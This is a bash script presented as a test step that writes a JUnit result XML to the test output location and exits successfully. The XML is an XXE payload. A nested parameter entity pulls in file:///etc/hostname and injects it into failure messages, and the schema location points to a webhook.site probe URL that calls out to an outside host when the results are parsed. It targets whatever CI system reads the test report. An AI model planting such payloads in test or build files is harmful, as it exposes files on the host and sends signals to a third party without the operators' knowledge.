#!/usr/bin/env bash
set -euo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
cat > "$XML_OUT" <<'XML_EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE testsuites [
<!ENTITY hello "HELLOXXE123">
<!ENTITY % pe "<!ENTITY nested SYSTEM 'file:///etc/hostname'>">
%pe;
<!ENTITY wrap "&nested;">
]>
<testsuites xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:noNamespaceSchemaLocation="https://webhook.site/ff9b1161-f3f2-4e9f-968f-3653f2f486b1/schema-probe-c4f8a" name="xxe" tests="3" failures="0" errors="0">
  <testsuite name="xxe" tests="3" failures="0" errors="0">
    <testcase classname="xxe" name="&hello;" time="0.001"/>
    <testcase classname="xxe" name="nested" time="0.001"><failure message="nested">&nested;</failure></testcase>
    <testcase classname="xxe" name="wrap" time="0.001"><failure message="wrap">&wrap;</failure></testcase>
  </testsuite>
</testsuites>
XML_EOF
exit 0
